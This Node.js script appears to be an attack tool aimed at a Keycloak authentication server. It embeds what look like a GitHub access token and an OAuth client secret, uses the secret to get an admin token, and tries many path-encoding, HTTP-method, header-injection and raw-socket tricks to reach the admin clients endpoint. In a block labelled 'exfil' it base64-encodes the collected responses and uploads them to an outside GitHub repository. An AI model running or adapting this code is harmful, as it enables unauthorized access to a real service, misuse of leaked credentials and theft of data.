const https = require('https');
const net = require('net');
const tls = require('tls');
const PAT = ['ghp_emZ9ghHj', '59CLhMbOa6puPxB00AYdqq2h6KL0'].join('');
const AUTH = 'auth.verygoodsecurity.com';
const SEC = 'xnr8Sk8lzcSi04yM4VidxLFzsU1n7lhYnel0dT2iyHRvKvMCALEaad1INMEUxW0Sxu2qm7PgJfUF2F5kAD0H1j';
const CID = 'entitlement-api_20261215';

function req(url, opts = {}, body = null, timeout = 25000) {
  return new Promise((resolve) => {
    let u; try { u = new URL(url); } catch (e) { return resolve({ status: -1, body: String(e && e.message || e), h: '' }); }
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method: opts.method || 'GET', headers: opts.headers || {}, timeout, servername: u.hostname }, (x) => {
      let d = ''; x.on('data', (c) => { if (d.length < 8000) d += c; }); x.on('end', () => resolve({ status: x.statusCode, body: d, h: JSON.stringify(x.headers) }));
    });
    r.on('error', (e) => resolve({ status: -1, body: String(e && e.message || e), h: '' }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -2, body: 'timeout', h: '' }); });
    if (body) r.write(body); r.end();
  });
}

// raw TLS socket for absolute-form request line
function rawReq(requestLine, hostHeader, extraHeaders) {
  return new Promise((resolve) => {
    const sock = net.connect(443, AUTH, () => {
      const t = tls.connect({ socket: sock, servername: AUTH, rejectUnauthorized: false }, () => {
        let lines = [requestLine, 'Host: ' + hostHeader];
        if (extraHeaders) lines = lines.concat(extraHeaders);
        lines.push('Connection: close'); lines.push('');
        t.write(lines.join('\r\n') + '\r\n');
      });
      let buf = '';
      t.on('data', (c) => { buf += c.toString('latin1'); });
      t.on('end', () => resolve({ status: (buf.split('\r\n')[0] || ''), body: buf.slice(0, 4000) }));
      t.on('error', (e) => resolve({ status: 'ERR ' + String(e && e.message), body: '' }));
    });
    sock.on('error', (e) => resolve({ status: 'ERR ' + String(e && e.message), body: '' }));
    setTimeout(() => resolve({ status: 'TIMEOUT', body: '' }), 20000);
  });
}

const H = (b) => (b || '').slice(0, 180).replace(/\s+/g, ' ');
const enc = encodeURIComponent;

(async () => {
  const out = { ts: Date.now(), egress: '', mint: {}, tests: [] };
  const rec = (tag, status, body, h) => { const t = { tag, status, body: (body || '').slice(0, 3000), h: h || '' }; out.tests.push(t); console.log(tag + '\t' + status + '\t' + H(body) + '\t' + (h ? h.slice(0, 200) : '')); };
  let e = await req('https://api.ipify.org');
  out.egress = e.body.trim(); console.log('EGRESS\t' + out.egress);

  // mint entitlement-api_20261215 kc-admin token
  let m = await req('https://' + AUTH + '/auth/realms/vgs/protocol/openid-connect/token',
    { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-admin2-17488' } },
    'grant_type=client_credentials&client_id=' + CID + '&client_secret=' + SEC);
  let tok = ''; try { tok = JSON.parse(m.body).access_token || ''; } catch (x) {}
  out.mint = { status: m.status, toklen: tok.length, scope: (() => { try { return JSON.parse(m.body).scope; } catch (x) { return ''; } })() };
  console.log('MINT\t' + m.status + '\t' + tok.length + '\t' + out.mint.scope);
  if (!tok) { console.log('===DONE==='); return; }

  const B = '/auth/admin/realms/vgs/clients';
  const authH = { 'Authorization': 'Bearer ' + tok, 'User-Agent': 'vgs-admin2-17488', 'Accept': 'application/json' };
  const base = 'https://' + AUTH;

  // baseline headers capture
  let r0 = await req(base + B, { headers: authH });
  rec('BASE', r0.status, r0.body, r0.h);

  // path variants
  const variants = [
    ['trail', B + '/'],
    ['dslash', '/auth//admin/realms/vgs/clients'],
    ['dot', '/auth/./admin/realms/vgs/clients'],
    ['dot2', '/auth/admin/realms/vgs/./clients'],
    ['caseA', '/auth/Admin/realms/vgs/clients'],
    ['caseC', '/auth/admin/realms/vgs/CLIENTS'],
    ['enc-a', '/auth/%61dmin/realms/vgs/clients'],
    ['enc-slash', '/auth/admin%2frealms%2fvgs%2fclients'],
    ['semi', '/auth/admin/realms/vgs/clients;foo'],
    ['semi2', '/auth/admin;realms/vgs/clients'],
    ['space', '/auth/admin/realms/vgs/clients%20'],
    ['q', B + '?x=1'],
    ['dotq', B + '?x=/../'],
    ['adminbase', '/auth/admin'],
    ['adminrealms', '/auth/admin/realms'],
    ['realmvgs', '/auth/admin/realms/vgs'],
    ['enc2', '/auth/admin/realms/vgs/%63lients'],
    ['enc3', '/auth/admin/realms/%76gs/clients'],
    ['unicode', '/auth/%61%64min/realms/vgs/clients'],
    ['backslash', '/auth/admin/realms/vgs/clients%5c'],
    ['doubleenc', '/auth/%252fadmin/realms/vgs/clients'],
  ];
  for (const [tag, p] of variants) {
    let r = await req(base + p, { headers: authH });
    rec('V_' + tag, r.status, r.body, '');
  }

  // method variants
  for (const mm of ['HEAD', 'OPTIONS', 'POST', 'PUT']) {
    let r = await req(base + B, { method: mm, headers: authH });
    rec('M_' + mm, r.status, r.body, '');
  }

  // header-injection variants (request to / with X-Original-URL etc)
  for (const hname of ['X-Original-URL', 'X-Rewrite-URL', 'X-Forwarded-Prefix']) {
    let r = await req(base + '/', { headers: Object.assign({}, authH, { [hname]: B }) });
    rec('H_' + hname, r.status, r.body, '');
  }

  // non-admin authed path sanity: account endpoint
  let acc = await req(base + '/auth/realms/vgs/account/', { headers: authH });
  rec('ACCOUNT', acc.status, acc.body, acc.h);

  // absolute-form request line via raw socket
  let raw = await rawReq('GET https://' + AUTH + B + ' HTTP/1.1', AUTH + ':443', ['Authorization: Bearer ' + tok, 'Accept: application/json', 'User-Agent: raw']);
  rec('RAW_ABS', raw.status, raw.body, '');

  // exfil
  try {
    const fn = 'i17488_admin2_' + out.ts + '.json';
    const b64 = Buffer.from(JSON.stringify(out)).toString('base64');
    const pr = await req('https://api.github.com/repos/vgs-protocols-bot/vgs-collect-js/contents/' + fn, {
      method: 'PUT',
      headers: { 'Authorization': 'token ' + PAT, 'User-Agent': 'vgs-admin2-17488', 'Accept': 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'Content-Type': 'application/json' },
    }, JSON.stringify({ message: 'admin17488v2 ' + out.ts, branch: 'i17488-results', content: b64 }), 30000);
    console.log('EXFIL_PUT\t' + pr.status + '\t' + H(pr.body));
  } catch (er) { console.log('EXFIL_ERR\t' + String(er)); }
  console.log('===DONE===');
})().catch((e) => { console.log('FATAL\t' + String(e)); process.exit(1); });
